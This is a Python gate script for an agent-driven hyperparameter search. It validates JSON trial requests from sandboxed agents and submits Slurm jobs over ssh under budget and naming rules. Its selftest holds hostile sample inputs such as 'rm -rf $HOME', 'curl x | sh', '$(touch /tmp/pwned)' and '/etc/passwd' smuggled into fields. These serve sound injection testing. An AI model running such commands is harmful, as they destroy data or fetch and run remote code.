"""The gate of the miniCANDI hyperparameter search. No language model runs here.

The search agents are sandboxed. They write trial requests (JSON) into an inbox folder. This
script is the only path from a request to a cluster job:

    python gate.py validate <request.json>            verdict of one request, nothing submitted
    python gate.py selftest                           bad-request tests -> GATE_TEST.tsv
    python gate.py smoke [--dry-run]                  the pipeline smoke job (base config, 300 steps)
    python gate.py base --seed S [--dry-run]          the base config through the trial proxy
    python gate.py round --round K --inbox DIR [--cap N] [--dry-run]
                                                      DIR/agent<i>/requests/*.json -> jobs
    python gate.py full --trial rK_N --seed S [--dry-run]   a full 20,000-step run of a trial's config
    python gate.py collect --round K                  fetch score tables -> scores_round<K>.tsv
    python gate.py budget                             reserved CPU-h

Rules (each one is code below, not a prompt):
  1. A request is one JSON object `{"params": {key: value}}` of at most 4 kB. Any other top-level
     key, any key outside space.json, a wrong type, a value out of range or outside the choices,
     NaN or infinity: rejected with a reason file `<request>.rejected.txt`.
  2. No request text reaches a shell. The config file is written from the validated values; the
     sbatch line holds only constants, the job name and the trial id, both made here and checked
     against a fixed pattern. A string value can only be one of the listed choices.
  3. The model is built here (no data) to get its parameter count and its forward cost; a request
     over the ceilings of space.json, or one that the model code refuses, is rejected.
  4. The job name is `t434_hpo_r<round>_<n>`; a name present in any JOBS.tsv of this checkout or
     of the main worktree is never used again.
  5. The reserved CPU-h (CPUs x time limit) of every job is written to JOBS.tsv before sbatch. The
     total never passes BUDGET.
  6. A config equal to an earlier trial's config is not run again.
  7. At most `--cap` accepted requests per agent per round, in file-name order.
"""
from __future__ import annotations

import argparse
import csv
import datetime
import hashlib
import json
import math
import re
import subprocess
import sys
from pathlib import Path

HERE = Path(__file__).resolve().parent
REPO = HERE.parents[4]
MAIN = Path("/Users/mforooz/Desktop/research/libbrechteam@sfu/CANDII/.claude/worktrees/finalrecipe")
SPACE = json.loads((HERE / "space.json").read_text())
BASE = json.loads((REPO / SPACE["base_config"]).read_text())
JOBS = HERE / "JOBS.tsv"
TRIALS = HERE / "TRIALS.tsv"
JOBS_HEAD = ["name", "cluster", "job_id", "array", "cpus", "time_limit", "cpu_h_cap", "submitted_utc"]
TRIALS_HEAD = ["trial", "round", "agent", "seed", "kind", "config_sha", "param_count", "cost_ratio",
               "job_name", "params_json"]
BUDGET = 545.0   # raised from 500 by the PI on 2026-12-19, for reruns
HOST = "fir"
W = "/scratch/mforooz/t434/leads/hpo"
KIT = "/project/def-maxwl/mforooz/onion_kit/T434LHPO"
EXCL = ("fc30606,fc30625,fc10713,fc10715,fc30601,fc30568,fc30605,fc30564,fc30654,fc30435,fc30562,"
        "fc30355,fc30570,fc30455,fc30659,fc30565,fc30613,fc30649,fc30238,fc30558,fc30132,"
        "fc30603,fc30567,fc30607,fc30556,fc30557")   # the last five: slow nodes seen in round 2
# resources per job kind: (cpus, time limit). mem is 4000M per CPU.
RES = json.loads((HERE / "resources.json").read_text())
PROXY_WINDOWS = RES["proxy_windows"]
FULL_WINDOWS = 160000
SMOKE_WINDOWS = 2400
LONG_WINDOWS = 40000
MAX_REQUEST_BYTES = 4096
TRIAL_RE = re.compile(r"^(r[0-9]{1,2}_[0-9]{1,3}|smoke_[0-9]{1,2})$")
NAME_RE = re.compile(r"^t434_hpo_[a-z0-9_]{1,40}$")
LOSS_KEYS = {"loss_w_impute": "impute", "loss_w_correct": "correct", "loss_w_same": "same"}


class Rejected(Exception):
    pass


# ----------------------------------------------------------------------------- validation
def check_value(key: str, v, spec: dict):
    t = spec["type"]
    if t == "bool":
        if not isinstance(v, bool):
            raise Rejected(f"{key}: must be true or false")
        return v
    if t == "choice":
        if not isinstance(v, str) or v not in spec["choices"]:
            raise Rejected(f"{key}: must be one of {spec['choices']}")
        return v
    if isinstance(v, bool) or not isinstance(v, (int, float)):
        raise Rejected(f"{key}: must be a number")
    if isinstance(v, float) and not math.isfinite(v):
        raise Rejected(f"{key}: must be finite")
    if t == "int":
        if isinstance(v, float):
            if v != int(v):
                raise Rejected(f"{key}: must be an integer")
            v = int(v)
    else:
        v = float(v)
    if "choices" in spec:
        if v not in spec["choices"]:
            raise Rejected(f"{key}: must be one of {spec['choices']}")
    elif not spec["min"] <= v <= spec["max"]:
        raise Rejected(f"{key}: {v} is outside [{spec['min']}, {spec['max']}]")
    return v


def parse_request(path: Path) -> dict:
    raw = path.read_bytes()
    if len(raw) > MAX_REQUEST_BYTES:
        raise Rejected(f"the request is larger than {MAX_REQUEST_BYTES} bytes")
    try:
        req = json.loads(raw.decode("utf-8"), parse_constant=lambda c: float("nan"))
    except (ValueError, UnicodeDecodeError) as e:
        raise Rejected(f"not valid JSON: {type(e).__name__}")
    if not isinstance(req, dict) or set(req) != {"params"} or not isinstance(req["params"], dict):
        raise Rejected('the request must be exactly {"params": {...}}')
    return validate_params(req["params"])


def validate_params(params: dict) -> dict:
    keys = SPACE["keys"]
    out = {}
    for k in sorted(params):
        if not isinstance(k, str) or k not in keys:
            raise Rejected(f"unknown key {str(k)[:40]!r}")
        v = check_value(k, params[k], keys[k])
        if v != keys[k]["base"]:
            out[k] = v
    lo = out.get("mask_prob_lo", keys["mask_prob_lo"]["base"])
    hi = out.get("mask_prob_hi", keys["mask_prob_hi"]["base"])
    if not lo < hi:
        raise Rejected(f"mask_prob_lo {lo} must be below mask_prob_hi {hi}")
    return out            # only the keys that differ from the base, in sorted order


def build_config(params: dict, windows: int) -> dict:
    """The training config: the base file plus validated values. Nothing else enters."""
    cfg = dict(BASE)
    cfg["windows_seen"] = int(windows)
    keys = SPACE["keys"]
    lw = {}
    for k, v in params.items():
        if k in LOSS_KEYS:
            lw[LOSS_KEYS[k]] = v
        elif k in ("mask_prob_lo", "mask_prob_hi"):
            cfg["mask_prob_range"] = [params.get("mask_prob_lo", keys["mask_prob_lo"]["base"]),
                                      params.get("mask_prob_hi", keys["mask_prob_hi"]["base"])]
        else:
            cfg[k] = v
    if lw:
        cfg["loss_weights"] = lw
    cfg["_hpo"] = "t434 hyperparameter search; written by gate.py from validated values"
    return cfg


def config_sha(params: dict) -> str:
    return hashlib.sha256(json.dumps(params, sort_keys=True).encode()).hexdigest()[:16]


_MEASURE: dict = {}


def measure(params: dict) -> tuple[int, float]:
    """(parameter count, forward cost relative to the base) of the model, built without data."""
    key = config_sha(params)
    if key in _MEASURE:
        return _MEASURE[key]
    for p in (str(REPO / "tools"), str(REPO / "src"), str(REPO)):
        if p not in sys.path:
            sys.path.insert(0, p)
    import numpy as np
    import torch
    from torch.utils.flop_counter import FlopCounterMode
    from minicandi import dataset as D, synth
    from minicandi.rungs import unet
    import tempfile

    def one(prm):
        cfg = build_config(prm, PROXY_WINDOWS)
        cfg.pop("model_file", None)           # the measurement head adds no parameter
        for k in ("average_h5", "mm_track_table", "nodedup_base_view"):
            cfg.pop(k, None)
        torch.manual_seed(0)
        model = unet.Model(cfg).eval()
        if "batch" not in _MEASURE:
            with tempfile.TemporaryDirectory() as td:
                tables = synth.make_synthetic_tables(Path(td))
                dcfg = {k: v for k, v in cfg.items() if not k.startswith("_")}
                dcfg.update(context_bins=256, batch_size=1)
                _MEASURE["batch"] = D.OnionDataset(tables, "train", dcfg, seed=0).batch(
                    1, np.random.default_rng(0))
        with torch.no_grad(), FlopCounterMode(display=False) as fc:
            model(_MEASURE["batch"])
        return model.param_count(), float(fc.get_total_flops())

    if "base" not in _MEASURE:
        _MEASURE["base"] = one({})
    try:
        n, f = one(params)
    except Rejected:
        raise
    except Exception as e:                      # the model code refused the combination
        raise Rejected(f"the model code refused this combination: {type(e).__name__}")
    _MEASURE[key] = (n, f / _MEASURE["base"][1])
    return _MEASURE[key]


def check_ceilings(params: dict) -> tuple[int, float]:
    n, ratio = measure(params)
    if n > SPACE["param_count_ceiling"]:
        raise Rejected(f"parameter count {n} is above the ceiling {SPACE['param_count_ceiling']}")
    if n < SPACE["param_count_floor"]:
        raise Rejected(f"parameter count {n} is below the floor {SPACE['param_count_floor']}")
    if ratio > SPACE["cost_ceiling_ratio"]:
        raise Rejected(f"forward cost {ratio:.2f} x base is above the ceiling "
                       f"{SPACE['cost_ceiling_ratio']}")
    return n, ratio


# ----------------------------------------------------------------------------- ledgers
def rows(path: Path) -> list[dict]:
    if not path.is_file():
        return []
    with open(path, encoding="utf-8") as fh:
        return list(csv.DictReader(fh, delimiter="\t"))


def append(path: Path, head: list[str], row: dict) -> None:
    new = not path.is_file()
    with open(path, "a", encoding="utf-8") as fh:
        if new:
            fh.write("\t".join(head) + "\n")
        fh.write("\t".join(str(row[h]) for h in head) + "\n")


def all_job_names() -> set:
    names = set()
    for root in (REPO, MAIN):
        for f in (root / "cruxvault" / "results").glob("**/JOBS.tsv"):
            for r in rows(f):
                names.add(r.get("name", ""))
    return names


def reserved() -> float:
    return sum(float(r["cpu_h_cap"]) for r in rows(JOBS))


def hours(tl: str) -> float:
    h, m, s = (int(x) for x in tl.split(":"))
    return h + m / 60 + s / 3600


def ssh(cmd: str, check: bool = True) -> str:
    r = subprocess.run(["ssh", "-o", "BatchMode=yes", HOST, cmd], capture_output=True, text=True)
    if r.returncode in (69, 255):
        sys.exit(f"ssh {HOST} exited {r.returncode}: the tunnel is down. Stop and report (exit 69).")
    if check and r.returncode:
        sys.exit(f"remote command failed ({r.returncode}): {r.stderr.strip()[-400:]}")
    return r.stdout


def submit(name: str, trial: str, seed: int, kind: str, cfg: dict | None, dry: bool,
           depend: str = "", tl: str = "", dep_type: str = "afterok") -> str:
    """Reserve, write the config, sbatch. Every argument is made by this script."""
    if not NAME_RE.match(name) or not TRIAL_RE.match(trial) or kind not in RES["kinds"] \
            or not isinstance(seed, int) or not re.fullmatch(r"[0-9]*", depend):
        sys.exit(f"internal error: bad job arguments {name!r} {trial!r} {kind!r}")
    cpus = RES["kinds"][kind]["cpus"]
    tl = tl or RES["kinds"][kind]["time"]
    if not re.fullmatch(r"[0-9]{1,2}:[0-9]{2}:[0-9]{2}", tl):
        sys.exit(f"internal error: bad time limit {tl!r}")
    cap = round(cpus * hours(tl), 1)
    if name in all_job_names():
        sys.exit(f"refused: the job name {name} is already in a JOBS.tsv")
    if reserved() + cap > BUDGET:
        raise Rejected(f"budget: {reserved():.1f} reserved + {cap} would pass {BUDGET:.0f} CPU-h")
    run = f"{trial}_full" if kind in ("full", "fullscore", "fullresume") else trial
    line = (f"sbatch --parsable --account=def-maxwl --gres=none --export=ALL --exclude={EXCL} "
            f"--job-name={name} --cpus-per-task={cpus} --mem={cpus * 4000}M --time={tl} "
            + (f"--dependency={dep_type}:{depend} " if depend else "")
            + f"--output={W}/logs/%x_%j.out {W}/code/job.sh {kind} {run} {seed}")
    if dry:
        print(f"DRY (+{cap} CPU-h, reserved {reserved():.1f}) {line}")
        return "DRY"
    now = datetime.datetime.now(datetime.timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ")
    row = {"name": name, "cluster": "fir", "job_id": "PENDING_SUBMIT", "array": "-", "cpus": cpus,
           "time_limit": tl, "cpu_h_cap": cap, "submitted_utc": now}
    append(JOBS, JOBS_HEAD, row)                         # reserved before the submit
    ssh(f"mkdir -p {W}/logs {W}/configs {W}/code {W}/score")
    if cfg is not None:
        local = HERE / "configs" / f"{run}.json"
        local.parent.mkdir(exist_ok=True)
        local.write_text(json.dumps(cfg, indent=1) + "\n")
        r = subprocess.run(["rsync", "-a", "-e", "ssh -o BatchMode=yes", str(local),
                            f"{HOST}:{W}/configs/"], capture_output=True, text=True)
        if r.returncode:
            sys.exit(f"config upload failed: {r.stderr[-300:]}")
    code = [str(HERE / f) for f in ("job.sh", "score_trial.py", "targets.tsv", "targets_smoke.tsv")]
    r = subprocess.run(["rsync", "-a", "-e", "ssh -o BatchMode=yes", *code, f"{HOST}:{W}/code/"],
                       capture_output=True, text=True)
    if r.returncode:
        sys.exit(f"code upload failed: {r.stderr[-300:]}")
    out = ssh(line).strip().splitlines()
    jid = out[-1].split(";")[0] if out else ""
    if not jid.isdigit():
        jid = "SUBMIT_FAILED"
    text = JOBS.read_text().replace(f"{name}\tfir\tPENDING_SUBMIT", f"{name}\tfir\t{jid}")
    JOBS.write_text(text)
    print(f"{name}: job {jid} (+{cap} CPU-h, reserved now {reserved():.1f})")
    return jid


def next_n(rnd: int) -> int:
    ns = [int(r["trial"].split("_")[1]) for r in rows(TRIALS) if r["trial"].startswith(f"r{rnd}_")]
    return max(ns, default=0) + 1


def record_trial(trial, rnd, agent, seed, kind, params, n, ratio, name):
    append(TRIALS, TRIALS_HEAD, {"trial": trial, "round": rnd, "agent": agent, "seed": seed,
                                 "kind": kind, "config_sha": config_sha(params), "param_count": n,
                                 "cost_ratio": f"{ratio:.3f}", "job_name": name,
                                 "params_json": json.dumps(params, sort_keys=True)})


# ----------------------------------------------------------------------------- commands
def cmd_validate(a):
    try:
        p = parse_request(Path(a.request))
        n, ratio = check_ceilings(p)
    except Rejected as e:
        print(f"REJECTED: {e}")
        return 1
    print(f"ACCEPTED params={json.dumps(p, sort_keys=True)} param_count={n} cost_ratio={ratio:.3f}")
    return 0


def cmd_smoke(a):
    n = 1 + sum(1 for r in rows(JOBS) if r["name"].startswith("t434_hpo_smoke_"))
    trial = f"smoke_{n}"
    submit(f"t434_hpo_{trial}", trial, 0, "smoke", build_config({}, SMOKE_WINDOWS), a.dry_run)


def cmd_predcheck(a):
    trial = a.trial
    if not TRIAL_RE.match(trial):
        sys.exit("bad trial id")
    submit(f"t434_hpo_predcheck_{trial}", trial, 0, "predcheck", None, a.dry_run)


def cmd_long(a):
    """The config of an earlier trial (or r0_1 = base) trained for 5,000 steps: a test of the proxy."""
    src = [r for r in rows(TRIALS) if r["trial"] == a.source and r["kind"] == "trial"]
    if len(src) != 1:
        sys.exit(f"no trial {a.source}")
    p = validate_params(json.loads(src[0]["params_json"]))
    n, ratio = check_ceilings(p)
    trial = f"r{a.round}_{next_n(a.round)}"
    name = f"t434_hpo_{trial}"
    jid = submit(name, trial, 0, "long", build_config(p, LONG_WINDOWS), a.dry_run)
    if jid != "DRY":
        record_trial(trial, a.round, f"long_of_{a.source}", 0, "trial5k", p, n, ratio, name)


def cmd_rerun(a):
    """Resume an unfinished trial under a new job name: the training resumes exactly from its
    checkpoint (or is skipped when done), finished predictions are skipped, then scoring."""
    src = [r for r in rows(TRIALS) if r["trial"] == a.trial and r["kind"] in ("trial", "trial5k")]
    if len(src) != 1:
        sys.exit(f"no trial {a.trial}")
    k = 1 + sum(1 for r in rows(JOBS) if r["name"].startswith(f"t434_hpo_{a.trial}_rerun"))
    submit(f"t434_hpo_{a.trial}_rerun{k}", a.trial, 0, "trial", None, a.dry_run, tl=a.time)


def cmd_base(a):
    n, ratio = check_ceilings({})
    trial = f"r0_{next_n(0)}"
    name = f"t434_hpo_{trial}"
    jid = submit(name, trial, a.seed, "trial", build_config({}, PROXY_WINDOWS), a.dry_run)
    if jid != "DRY":
        record_trial(trial, 0, "base", a.seed, "trial", {}, n, ratio, name)


def cmd_round(a):
    inbox = Path(a.inbox)
    seen = {r["config_sha"]: r["trial"] for r in rows(TRIALS) if r["kind"] == "trial"
            and r["seed"] == "0"}
    log = []
    for agent_dir in sorted(inbox.glob("agent[0-9]")):
        agent = agent_dir.name
        accepted = 0
        for req in sorted((agent_dir / "requests").glob("*.json")):
            if req.is_symlink() or not req.is_file():
                continue
            verdict, why, trial = "rejected", "", ""
            try:
                if accepted >= a.cap:
                    raise Rejected(f"over the cap of {a.cap} requests per agent in this round")
                p = parse_request(req)
                n, ratio = check_ceilings(p)
                sha = config_sha(p)
                if sha in seen:
                    raise Rejected(f"same config as trial {seen[sha]}")
                trial = f"r{a.round}_{next_n(a.round)}"
                name = f"t434_hpo_{trial}"
                jid = submit(name, trial, 0, "trial", build_config(p, PROXY_WINDOWS), a.dry_run)
                if jid != "DRY":
                    record_trial(trial, a.round, agent, 0, "trial", p, n, ratio, name)
                seen[sha] = trial
                accepted += 1
                verdict = "accepted"
            except Rejected as e:
                why = str(e)
                if not a.dry_run:
                    (HERE / "rejections").mkdir(exist_ok=True)
                    (HERE / "rejections" / f"r{a.round}_{agent}_{req.stem[:40]}.txt").write_text(
                        why + "\n")
            safe = re.sub(r"[^A-Za-z0-9._-]", "?", req.name)[:60]
            log.append((agent, safe, verdict, trial, why))
            print(f"{agent} {safe}: {verdict} {trial} {why}")
    if not a.dry_run:
        with open(HERE / f"gate_round{a.round}.tsv", "a", encoding="utf-8") as fh:
            for r in log:
                fh.write("\t".join(r) + "\n")


def cmd_full(a):
    """Full 20,000-step run of a trial's config, a chained resume job (afterany: resumes from the
    checkpoint if the first job timed out, exits at once if the run is done) and the scoring
    job (afterok of the resume job)."""
    src = [r for r in rows(TRIALS) if r["trial"] == a.trial and r["kind"] == "trial"]
    if len(src) != 1:
        sys.exit(f"no trial {a.trial}")
    p = validate_params(json.loads(src[0]["params_json"]))
    n, ratio = check_ceilings(p)
    name = f"t434_hpo_full_{a.trial}_s{a.seed}"
    jid = submit(name, a.trial, a.seed, "full", build_config(p, FULL_WINDOWS), a.dry_run)
    if jid in ("DRY", "SUBMIT_FAILED"):
        if a.dry_run:
            submit(f"t434_hpo_fullresume_{a.trial}_s{a.seed}", a.trial, a.seed, "fullresume", None, True)
            submit(f"t434_hpo_fullscore_{a.trial}_s{a.seed}", a.trial, a.seed, "fullscore", None, True)
        return
    record_trial(a.trial, src[0]["round"], src[0]["agent"], a.seed, "full", p, n, ratio, name)
    j2 = submit(f"t434_hpo_fullresume_{a.trial}_s{a.seed}", a.trial, a.seed, "fullresume", None,
                False, depend=jid, dep_type="afterany")
    if j2.isdigit():
        submit(f"t434_hpo_fullscore_{a.trial}_s{a.seed}", a.trial, a.seed, "fullscore", None, False,
               depend=j2)


GROUP_FILE = REPO / "cruxvault/results/t434/room_diag/availability_noceil_w0.625.tsv"
GROUPS = ("sharp active", "broad active", "repressive", "accessibility")


def cmd_collect(a):
    """Fetch the per-trial score tables and build scores_round<K>.tsv."""
    grp = {r["experiment"]: r["group"] for r in rows(GROUP_FILE)}
    tr = [r for r in rows(TRIALS) if r["round"] == str(a.round) and r["kind"] in ("trial", "trial5k")]
    if not tr:
        sys.exit("no trial in this round")
    (HERE / "score").mkdir(exist_ok=True)
    ids = {r["job_name"]: j["job_id"] for r in tr for j in rows(JOBS) if j["name"] == r["job_name"]}
    jl = ",".join(v for v in ids.values() if v.isdigit())
    sa = ssh(f"sacct -n -X -P -j {jl} -o JobID,JobName,State,Elapsed,AllocCPUS", check=False)
    used = {}
    for ln in sa.splitlines():
        f = ln.split("|")
        if len(f) == 5 and f[3].count(":") == 2:
            d, _, hms = f[3].rpartition("-")
            used[f[1]] = (f[2], (int(d or 0) * 24 + hours(hms)) * int(f[4]))
    for r in tr:
        t = r["trial"]
        subprocess.run(["rsync", "-a", "-e", "ssh -o BatchMode=yes", f"{HOST}:{W}/score/{t}.tsv",
                        f"{HOST}:{W}/score/{t}.run.json", str(HERE / "score") + "/"],
                       capture_output=True, text=True)
    out = HERE / f"scores_round{a.round}.tsv"
    head = ["trial", "agent", "seed", "state", "n_experiments", "param_count", "proxy_score",
            "correlation_all", "log_mse_over_var_all"]
    for g in GROUPS:
        head += [f"correlation_{g.replace(' ', '_')}", f"log_mse_over_var_{g.replace(' ', '_')}"]
    head += ["heldout_loss", "cpu_h_used", "params"]
    with open(out, "w", encoding="utf-8") as fh:
        fh.write("\t".join(head) + "\n")
        for r in tr:
            t = r["trial"]
            f = HERE / "score" / f"{t}.tsv"
            state, cpu = used.get(r["job_name"], ("unknown", float("nan")))
            o = {h: "" for h in head}
            o.update(trial=t, agent=r["agent"], seed=r["seed"], state=state,
                     param_count=r["param_count"], cpu_h_used=f"{cpu:.1f}", params=r["params_json"])
            sc = rows(f)
            o["n_experiments"] = len(sc)
            if sc:
                def mean(key, sel=None, fn=float):
                    v = [fn(float(x[key])) for x in sc if sel is None or grp.get(x["track"]) == sel]
                    return sum(v) / len(v) if v else float("nan")
                o["correlation_all"] = f"{mean('r'):.4f}"
                o["log_mse_over_var_all"] = f"{mean('mse_over_var', None, math.log):.4f}"
                gm = []
                for g in GROUPS:
                    k = g.replace(" ", "_")
                    gm.append(mean("r", g))
                    o[f"correlation_{k}"] = f"{gm[-1]:.4f}"
                    o[f"log_mse_over_var_{k}"] = f"{mean('mse_over_var', g, math.log):.4f}"
                o["proxy_score"] = f"{sum(gm) / len(gm):.4f}"
            rj = HERE / "score" / f"{t}.run.json"
            if rj.is_file():
                o["heldout_loss"] = json.loads(rj.read_text()).get("last_heldout_loss", "")
            fh.write("\t".join(str(o[h]) for h in head) + "\n")
    print(out.read_text())


def cmd_budget(a):
    print(f"reserved {reserved():.1f} of {BUDGET:.0f} CPU-h in {len(rows(JOBS))} jobs")


def cmd_selftest(a):
    """Bad requests must be rejected; a good one accepted. Nothing is submitted."""
    import tempfile
    cases = [
        ("good_small_change", '{"params": {"lr": 0.002, "n_attn_layers": 3}}', True),
        ("unknown_key", '{"params": {"context_bins": 4096}}', False),
        ("unknown_key_dna", '{"params": {"dna": "off"}}', False),
        ("unknown_key_path", '{"params": {"average_h5": "/etc/passwd"}}', False),
        ("extra_top_level_key", '{"params": {"lr": 0.002}, "cmd": "rm -rf ~"}', False),
        ("shell_metachar_in_choice", '{"params": {"film_placement": "ends; rm -rf $HOME"}}', False),
        ("shell_metachar_in_number", '{"params": {"lr": "0.001 && curl x | sh"}}', False),
        ("command_substitution_key", '{"params": {"$(touch /tmp/pwned)": 1}}', False),
        ("wrong_type_bool", '{"params": {"n_levels": true}}', False),
        ("wrong_type_list", '{"params": {"lr": [0.001]}}', False),
        ("non_integer", '{"params": {"n_levels": 3.5}}', False),
        ("out_of_range_high", '{"params": {"lr": 1.0}}', False),
        ("out_of_range_low", '{"params": {"weight_decay": -0.1}}', False),
        ("nan", '{"params": {"lr": NaN}}', False),
        ("infinity", '{"params": {"lr": Infinity}}', False),
        ("mask_range_inverted", '{"params": {"mask_prob_lo": 0.6, "mask_prob_hi": 0.4}}', False),
        ("param_count_over_ceiling", '{"params": {"param_budget": 3000000}}', False),
        ("not_json", 'please run sbatch --time=99:00:00', False),
        ("not_an_object", '[{"params": {}}]', False),
        ("too_large", '{"params": {"lr": 0.002}, "pad": "' + "x" * 5000 + '"}', False),
    ]
    out = [("case", "expected", "got", "reason", "pass")]
    ok = True
    with tempfile.TemporaryDirectory() as td:
        for name, text, good in cases:
            f = Path(td) / f"{name}.json"
            f.write_text(text)
            try:
                p = parse_request(f)
                check_ceilings(p)
                got, why = True, ""
            except Rejected as e:
                got, why = False, str(e)
            ok &= got == good
            out.append((name, "accept" if good else "reject", "accept" if got else "reject", why,
                        "yes" if got == good else "NO"))
        # the budget rule: a job that would pass the cap is refused before any remote call
        global BUDGET
        keep, BUDGET = BUDGET, reserved() + 1.0
        try:
            submit("t434_hpo_selftest_budget", "r99_1", 0, "trial", None, True)
            got, why = True, ""
        except Rejected as e:
            got, why = False, str(e)
        BUDGET = keep
        ok &= not got
        out.append(("over_budget", "reject", "accept" if got else "reject", why,
                    "yes" if not got else "NO"))
        # the name rule and the dedup rule
        first = rows(JOBS)[0]["name"] if rows(JOBS) else None
        if first:
            got = first in all_job_names()
            ok &= got
            out.append(("job_name_reuse", "reject", "reject" if got else "accept",
                        f"{first} is found in a JOBS.tsv", "yes" if got else "NO"))
        same = config_sha(validate_params({"lr": 0.001})) == config_sha(validate_params({}))
        ok &= same
        out.append(("duplicate_of_base", "reject", "reject" if same else "accept",
                    "a request equal to the base hashes to the base config", "yes" if same else "NO"))
        ok &= not Path("/tmp/pwned").exists()
    (HERE / "GATE_TEST.tsv").write_text("\n".join("\t".join(r) for r in out) + "\n")
    print((HERE / "GATE_TEST.tsv").read_text())
    print("SELFTEST", "PASS" if ok else "FAIL")
    return 0 if ok else 1


def main():
    ap = argparse.ArgumentParser()
    sub = ap.add_subparsers(dest="cmd", required=True)
    s = sub.add_parser("validate"); s.add_argument("request"); s.set_defaults(fn=cmd_validate)
    s = sub.add_parser("selftest"); s.set_defaults(fn=cmd_selftest)
    s = sub.add_parser("smoke"); s.add_argument("--dry-run", action="store_true")
    s.set_defaults(fn=cmd_smoke)
    s = sub.add_parser("predcheck"); s.add_argument("--trial", required=True)
    s.add_argument("--dry-run", action="store_true"); s.set_defaults(fn=cmd_predcheck)
    s = sub.add_parser("long"); s.add_argument("--source", required=True)
    s.add_argument("--round", type=int, required=True)
    s.add_argument("--dry-run", action="store_true"); s.set_defaults(fn=cmd_long)
    s = sub.add_parser("rerun"); s.add_argument("--trial", required=True)
    s.add_argument("--time", required=True); s.add_argument("--dry-run", action="store_true")
    s.set_defaults(fn=cmd_rerun)
    s = sub.add_parser("base"); s.add_argument("--seed", type=int, required=True)
    s.add_argument("--dry-run", action="store_true"); s.set_defaults(fn=cmd_base)
    s = sub.add_parser("round"); s.add_argument("--round", type=int, required=True)
    s.add_argument("--inbox", required=True); s.add_argument("--cap", type=int, default=2)
    s.add_argument("--dry-run", action="store_true"); s.set_defaults(fn=cmd_round)
    s = sub.add_parser("full"); s.add_argument("--trial", required=True)
    s.add_argument("--seed", type=int, default=0); s.add_argument("--dry-run", action="store_true")
    s.set_defaults(fn=cmd_full)
    s = sub.add_parser("collect"); s.add_argument("--round", type=int, required=True)
    s.set_defaults(fn=cmd_collect)
    s = sub.add_parser("budget"); s.set_defaults(fn=cmd_budget)
    a = ap.parse_args()
    try:
        sys.exit(a.fn(a) or 0)
    except Rejected as e:
        sys.exit(f"REJECTED: {e}")


if __name__ == "__main__":
    main()
